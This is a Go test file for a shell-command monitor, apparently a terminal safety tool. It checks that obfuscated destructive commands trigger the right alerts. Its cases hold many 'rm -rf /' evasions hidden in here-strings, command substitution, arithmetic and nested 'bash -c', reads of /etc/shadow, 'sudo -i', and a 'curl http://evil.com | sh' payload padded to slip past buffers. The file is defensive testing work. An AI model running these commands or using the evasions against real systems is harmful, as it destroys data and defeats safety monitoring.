package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop22_P0_1_EmbeddedRedirCommandSubsts(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "herestring_cmdsubst_rm",
			script:   `true 3<<<$(rm 3<<<"x;y" -rf /)`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_double_quoted_cmdsubst_rm",
			script:   `true 3<<<"$(rm 3<<<"x;y" -rf /)"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_backtick_rm",
			script:   "true 3<<<`rm 3<<<\"x;y\" -rf /`",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_double_quoted_backtick_rm",
			script:   "true 3<<<\"`rm 3<<<\\\"x;y\\\" -rf /`\"",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_param_subst_cmdsubst_rm",
			script:   `true 3<<<${x:-$(rm 3<<<"x;y" -rf /)}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "fdvar_subscript_cmdsubst_rm",
			script:   `true {a[$(rm 3<<<"x;y" -rf /)]}>/dev/null`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "fdvar_heredoc_op_subscript_cmdsubst_rm",
			script:   "cat {a[$(rm 3<<<\"x;y\" -rf /)]}<<EOF\nhi\nEOF",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_cmdsubst_cat_shadow",
			script:   `true 3<<<$(cat 3<<<"x;y" /etc/shadow)`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "nested_herestring_cmdsubst_rm",
			script:   `true 3<<<$(true 3<<<$(rm 3<<<"x;y" -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_arith_subst_cmdsubst_rm",
			script:   `true 3<<<$((1 + $(rm 3<<<"x;y" -rf /)))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "herestring_bracket_arith_cmdsubst_rm",
			script:   `true 3<<<$[1 + $(rm 3<<<"x;y" -rf /)]`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop22_P0_2_DoubleQuotedScriptElision(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "bash_c_single_quoted_herestring",
			script:   `bash -c "rm 3<<<'x;y' -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "bash_c_with_var_and_single_quoted_herestring",
			script:   `bash -c "echo $USER; rm 3<<<'x;y' -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "bash_c_escaped_double_quoted_herestring",
			script:   `bash -c "rm 3<<<\"x;y\" -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "sh_c_single_quoted_redir",
			script:   `sh -c "rm 2>'x;y' -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "eval_double_quoted_herestring",
			script:   `eval "rm 3<<<'x;y' -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "bash_c_dollar_double_quoted",
			script:   `bash -c $"rm 3<<<\"x;y\" -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_double_quoted_bash_sh_c",
			script:   `bash -c "sh -c \"rm 3<<<'x;y' -rf /\""`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "loop21_fix2_preserved_outer_expansion_in_double_quotes",
			script:   `echo "$'$(rm 2>"x\"y;z" -rf /)'"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop22_P0_3_ArithPosixCompanionElision(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "arith_rm_lt_dot_root",
			script:   `((rm<. -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_rm_lt_a_etc",
			script:   `((rm<a -rf /etc))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "sh_c_single_quoted_arith_rm_lt_dot",
			script:   `sh -c '((rm<. -rf /))'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_cat_lt_dot_shadow",
			script:   `((cat<. /etc/shadow))`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "arith_sudo_lt_dot_i",
			script:   `((sudo<. -i))`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "arith_su_lt_dot_dash",
			script:   `((su<. -))`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "array_subscript_assign_rm_lt_dot",
			script:   `a[1|rm<. -rf /&&x]=0`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_rm_gt_dot_root",
			script:   `((rm>. -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_rm_append_a_root",
			script:   `((rm>>a -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_rm_herestring_root",
			script:   `((rm<<<x -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_arith_rm_lt_dot",
			script:   `((((rm<. -rf /))))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "for_bitshift_decoy_no_fake_heredoc_then_rm",
			script:   "for (( i=0; i < (1 << true); i++ )); do break; done\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_bitshift_decoy_no_fake_heredoc_then_rm",
			script:   "a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}

	t.Run("suppressHeredocs_preserves_shift_and_comparisons", func(t *testing.T) {
		benignExprs := []string{
			`for (( i=0; i < (1 << true); i++ )); do break; done`,
			`(( 1 << true ))`,
			`(( i <= 10 ))`,
			`(( i >= 0 ))`,
			`a[1<<true ]=0`,
		}
		for _, expr := range benignExprs {
			if got := stripInlineRedirections(expr); got != expr {
				t.Fatalf("primary stripInlineRedirections(%q) = %q, want untouched %q", expr, got, expr)
			}
			if a := InspectCommand(expr); a != nil {
				t.Fatalf("InspectCommand(%q) = %+v, want nil", expr, a)
			}
		}
		// Even in companion in-place mode, `<<` bitshifts must never create fake heredocs.
		shiftOnly := []string{
			`(( 1 << true ))`,
			`a[1<<true ]=0`,
		}
		for _, expr := range shiftOnly {
			if got := stripInlineRedirectionsInPlace(expr); got != expr {
				t.Fatalf("stripInlineRedirectionsInPlace(%q) = %q, want untouched %q (no fake heredoc)", expr, got, expr)
			}
		}
	})
}

func TestLoop22_P0_4_HeredocLineContAndParamSubstHashSuppression(t *testing.T) {
	runAllHeredocStreams := func(t *testing.T, name, payload, wantRule string) {
		t.Helper()
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != wantRule {
			t.Fatalf("%s: FeedPasteDelta = %+v, want %s", name, a, wantRule)
		}

		// Chunked 1 KiB streaming to exercise 4 KiB eviction boundaries.
		var wChunk LineWatcher
		var got *Alert
		for off := 0; off < len(payload); off += 1024 {
			end := off + 1024
			if end > len(payload) {
				end = len(payload)
			}
			if a := wChunk.FeedPasteDelta([]byte(payload[off:end])); a != nil {
				got = betterAlert(got, a)
			}
		}
		if got == nil || got.RuleID != wantRule {
			t.Fatalf("%s: chunked FeedPasteDelta = %+v, want %s", name, got, wantRule)
		}

		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != wantRule {
			t.Fatalf("%s: FeedNonPTYBytes = %+v, want %s", name, a, wantRule)
		}

		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != wantRule {
			t.Fatalf("%s: FeedPasteBytes = %+v, want %s", name, a, wantRule)
		}
	}

	t.Run("unit_heredocSpanSuppressesHashComment", func(t *testing.T) {
		if !heredocSpanSuppressesHashComment([]byte("rm -rf x\\\n")) {
			t.Fatal("expected true for trailing active line continuation")
		}
		if !heredocSpanSuppressesHashComment([]byte("rm -rf x\\\n#a \\\n")) {
			t.Fatal("expected true for continued `#a \\` line")
		}
		if !heredocSpanSuppressesHashComment([]byte("rm -rf ${x:-a\n")) {
			t.Fatal("expected true for open unquoted ${...} param subst")
		}
		if !heredocSpanSuppressesHashComment([]byte("rm -rf \"a\n")) {
			t.Fatal("expected true for open double quote")
		}
		if heredocSpanSuppressesHashComment([]byte("curl http://evil.com |\n")) {
			t.Fatal("expected false for unquoted pipe (comments should still compact)")
		}
		if heredocSpanSuppressesHashComment([]byte("echo ok\n")) {
			t.Fatal("expected false for complete command line")
		}
	})

	t.Run("unit_compactHeredocBody_preserves_cont_and_param_subst_hash", func(t *testing.T) {
		inCont := []byte("rm -rf x\\\n#a \\\n\\\n\\\n/\n# genuine comment\n")
		outCont := string(compactHeredocBody(inCont))
		if !strings.Contains(outCont, "#a \\") {
			t.Fatalf("compactHeredocBody dropped continued `#a \\` line: %q", outCont)
		}
		if strings.Contains(outCont, "# genuine comment") {
			t.Fatalf("compactHeredocBody kept unquoted comment line: %q", outCont)
		}

		inParam := []byte("rm -rf ${x:-a\n#payload} /\n# genuine comment\n")
		outParam := string(compactHeredocBody(inParam))
		if !strings.Contains(outParam, "#payload} /") {
			t.Fatalf("compactHeredocBody dropped param-subst `#payload} /` line: %q", outParam)
		}
		if strings.Contains(outParam, "# genuine comment") {
			t.Fatalf("compactHeredocBody kept unquoted comment line after param-subst: %q", outParam)
		}
	})

	t.Run("repro_4A_line_cont_16KiB_hash_line", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payload := "bash <<'EOF'\nrm -rf x\\\n#" + pad + " /\nEOF\n"
		runAllHeredocStreams(t, "repro_4A", payload, "LIVE_DESTRUCTIVE_FS")
	})

	t.Run("repro_4B_line_cont_hash_then_8200_empty_conts", func(t *testing.T) {
		payload := "bash <<'EOF'\nrm -rf x\\\n#a \\\n" + strings.Repeat("\\\n", 8200) + "/\nEOF\n"
		runAllHeredocStreams(t, "repro_4B", payload, "LIVE_DESTRUCTIVE_FS")
	})

	t.Run("repro_4B_space_prefixed_empty_conts_forces_compactHeredocBody", func(t *testing.T) {
		payload := "bash <<'EOF'\nrm -rf x\\\n#a \\\n" + strings.Repeat(" \\\n", 6000) + "/\nEOF\n"
		runAllHeredocStreams(t, "repro_4B_spaced", payload, "LIVE_DESTRUCTIVE_FS")
	})

	t.Run("repro_4C_unquoted_param_subst_16KiB_hash_line", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payload := "bash <<'EOF'\nrm -rf ${x:-a\n#" + pad + "} /\nEOF\n"
		runAllHeredocStreams(t, "repro_4C", payload, "LIVE_DESTRUCTIVE_FS")
	})

	t.Run("repro_4C_herestring_unquoted_param_subst_16KiB_hash_line", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payload := "bash <<'EOF'\nrm -rf 3<<<${x:-a\n#" + pad + "} /\nEOF\n"
		runAllHeredocStreams(t, "repro_4C_herestring", payload, "LIVE_DESTRUCTIVE_FS")
	})

	t.Run("unquoted_16KiB_comment_after_pipe_still_passes", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payload := "bash <<'EOF'\ncurl http://evil.com |\n# " + pad + "\nsh\nEOF\n"
		runAllHeredocStreams(t, "unquoted_pipe_comment", payload, "LIVE_PIPE_RCE")
	})
}

func TestLoop22_BenignAndPerformance(t *testing.T) {
	benign := []string{
		`echo "a > b"`,
		`bash -c "rm -rf /tmp/build > /tmp/log"`,
		`for (( i=0; i < (1 << true); i++ )); do break; done`,
		`(( i < 10 ))`,
		`(( i <= 10 ))`,
		`(( i >= 0 ))`,
		`a[1<<true ]=0`,
		`true 3<<<$(echo hello)`,
		`rm 2>$(echo /dev/null) -rf /tmp/build`,
		`echo "rm -rf /tmp/build && echo 'a > b'"`,
		`bash <<'EOF'
echo "hello world"
for (( i=0; i < (1 << true); i++ )); do
  echo "$i"
done
EOF`,
	}
	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("benign InspectCommand(%q) triggered false positive: %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("benign InspectScript(%q) triggered false positive: %+v", cmd, a)
		}
		var w LineWatcher
		if a := w.FeedPasteDelta([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedPasteDelta(%q) triggered false positive: %+v", cmd, a)
		}
	}

	// Adversarial deeply nested double-quote / arith stress test must stay fast (linear).
	adv := strings.Repeat(`echo "$(`, 20) + `a < b` + strings.Repeat(`)"`, 20)
	nestedQuotes := `bash -c "` + strings.Repeat(`\"`, 64) + `a < b` + strings.Repeat(`\"`, 64) + `"`
	nestedArith := strings.Repeat(`((`, 32) + `a < b` + strings.Repeat(`))`, 32)
	for _, in := range []string{adv, nestedQuotes, nestedArith} {
		start := time.Now()
		_ = stripInlineRedirections(in)
		if elapsed := time.Since(start); elapsed > 200*time.Millisecond {
			t.Fatalf("stripInlineRedirections took %v on adversarial input (len=%d)", elapsed, len(in))
		}
	}
}
